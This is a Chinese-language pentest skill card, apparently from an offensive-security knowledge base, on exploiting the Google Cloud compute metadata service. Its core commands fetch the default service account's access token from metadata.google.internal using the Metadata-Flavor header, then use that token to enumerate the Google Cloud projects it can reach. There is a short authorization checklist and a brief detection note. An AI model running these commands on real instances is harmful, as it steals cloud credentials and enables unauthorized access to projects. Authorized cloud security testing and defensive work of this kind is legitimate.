---
title: "GCP：GCP 元数据面（利用）"
severity: critical
product: ""
versions: ""
ports: ""
keywords: "gcp,元数据面,利用,next-gen,cloud,gcp-compute-metadata-attack,md,｜云安全·攻击利用阶段｜metadata,google,internal,需特殊头,自带防线,头绕过即凭证泄露,——,利用手法"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/cloud/gcp-compute-metadata-attack.md"
---

# GCP：GCP 元数据面（利用）

> 域：云安全 · 阶段：攻击利用 · 难度：进阶
> 定位：metadata.google.internal 需特殊头（自带防线），头绕过即凭证泄露 —— 利用手法

## 目标与场景
基于侦察结果实施最小化利用验证，每步留证据（命令+输出），不破坏业务。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
TOKEN=$(curl -s -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token' | python -c 'import json,sys;print(json.load(sys.stdin)["access_token"])')
curl -s -H "Authorization: Bearer $TOKEN" 'https://cloudresourcemanager.googleapis.com/v1/projects'
# 无头绕过测试：直接不带 Metadata-Flavor 应 403（确认防线）
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 命令权限不足时先确认身份与角色边界，再申请授权扩面

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：gcp
- 用 skill_search 检索：compute-metadata
- 用 skill_search 检索：利用
